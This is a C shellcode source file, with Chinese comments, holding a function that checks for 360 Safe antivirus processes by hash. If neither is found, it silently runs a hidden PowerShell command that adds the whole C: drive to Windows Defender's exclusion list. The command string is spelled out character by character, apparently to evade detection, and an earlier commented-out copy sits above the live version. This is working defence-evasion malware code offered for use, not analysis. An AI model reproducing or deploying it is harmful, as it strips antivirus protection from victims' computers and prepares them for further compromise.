#include "shellcode.h"
#include "Common.h"
//
//SC_EXPORT void WINAPI export_adda(PSCENV env)
//{
//	// powershell -ExecutionPolicy Bypass -Command "Add-MpPreference -ExclusionPath 'C:\'"
//	// powershell -ExecutionPolicy Bypass -Command "Add-MpPreference -ExclusionPath 'C:\'"
//	//char cmd[] = { 'p','o','w','e','r','s','h','e','l','l',' ',
//	//	'-','E','x','e','c','u','t','i','o','n','P','o','l','i','c','y',' '
//	//	,'B','y','p','a','s','s',' ',
//	//	'-','C','o','m','m','a','n','d',' ',
//	//	'\"','A','d','d','-','M','p','P','r','e','f','e','r','e','n','c','e',' ',
//	//	'-','E','x','c','l','u','s','i','o','n','P','a','t','h',' ',
//	//	'\'','C',':','\\','\'','\"',
//	//	'\0' };
//
//	const char* cmd = "powershell -ExecutionPolicy Bypass -Command \"Add-MpPreference -ExclusionPath 'C:\\'\"";
//	// 配置进程启动信息
//	STARTUPINFOA si;
//	env->m_pfnmemset(&si, 0, sizeof(STARTUPINFOA));  // 关键修正：传递地址 &si
//	// 设置必须的字段
//	si.cb = sizeof(STARTUPINFOA);     // 必须初始化 cb 字段
//	si.dwFlags = STARTF_USESHOWWINDOW; // 使用 wShowWindow 字段
//	si.wShowWindow = SW_HIDE;         // 隐藏窗口
//	PROCESS_INFORMATION pi;
//	env->m_pfnmemset(&pi, 0, sizeof(PROCESS_INFORMATION)); // 新增清零操作
//
//	// 创建进程执行命令
//	if (env->m_pfnCreateProcessA(
//		NULL,                   // 不指定可执行文件路径
//		(char*)cmd,					// 命令行指令
//		NULL,                   // 进程句柄不可继承
//		NULL,                   // 线程句柄不可继承
//		FALSE,                  // 不继承句柄
//		0x08000000,				// 不创建新窗口
//		NULL,                   // 使用父进程环境
//		NULL,                   // 使用父进程目录
//		&si,                    // 启动信息
//		&pi))                   // 进程信息
//	{
//		// 等待命令执行完成
//		env->m_pfnWaitForSingleObject(pi.hProcess, 0xFFFFFFFF);
//
//		// 清理进程句柄
//		env->m_pfnCloseHandle(pi.hProcess);
//		env->m_pfnCloseHandle(pi.hThread);
//	}
//}

typedef BOOL(*pFindProcessByHash)(int processNameHash, PSCENV pEnv);
SC_EXPORT_DATA(pFindProcessByHash, import_FindProcessByHash)

SC_EXPORT void WINAPI export_adda(PSCENV env)
{
//'360tray.exe' is : 0xd7ece2 (14150882)
	if (import_FindProcessByHash(0xd7ece2,env)) return;//360Safe
//'360Safe.exe' is : 0xd6a0f9 (14065913)
	if (import_FindProcessByHash(0xd6a0f9, env)) return;//360Tray

	// powershell -ExecutionPolicy Bypass -Command "Add-MpPreference -ExclusionPath 'C:\'"
// powershell -ExecutionPolicy Bypass -Command "Add-MpPreference -ExclusionPath 'C:\'"
	char cmd[] = { 'p','o','w','e','r','s','h','e','l','l',' ',
		'-','E','x','e','c','u','t','i','o','n','P','o','l','i','c','y',' '
		,'B','y','p','a','s','s',' ',
		'-','C','o','m','m','a','n','d',' ',
		'\"','A','d','d','-','M','p','P','r','e','f','e','r','e','n','c','e',' ',
		'-','E','x','c','l','u','s','i','o','n','P','a','t','h',' ',
		'\'','C',':','\\','\'','\"',
		'\0' };

	// 配置进程启动信息
	STARTUPINFOA si;
	env->m_pfnmemset(&si, 0, sizeof(STARTUPINFOA));  // 关键修正：传递地址 &si
	// 设置必须的字段
	si.cb = sizeof(STARTUPINFOA);     // 必须初始化 cb 字段
	si.dwFlags = STARTF_USESHOWWINDOW; // 使用 wShowWindow 字段
	si.wShowWindow = SW_HIDE;         // 隐藏窗口
	PROCESS_INFORMATION pi;
	env->m_pfnmemset(&pi, 0, sizeof(PROCESS_INFORMATION)); // 新增清零操作

	// 创建进程执行命令
	if (env->m_pfnCreateProcessA(
		NULL,                   // 不指定可执行文件路径
		cmd,					// 命令行指令
		NULL,                   // 进程句柄不可继承
		NULL,                   // 线程句柄不可继承
		FALSE,                  // 不继承句柄
		0x08000000,				// 不创建新窗口
		NULL,                   // 使用父进程环境
		NULL,                   // 使用父进程目录
		&si,                    // 启动信息
		&pi))                   // 进程信息
	{
		// 等待命令执行完成
		env->m_pfnWaitForSingleObject(pi.hProcess, 0xFFFFFFFF);

		// 清理进程句柄
		env->m_pfnCloseHandle(pi.hProcess);
		env->m_pfnCloseHandle(pi.hThread);
	}
}

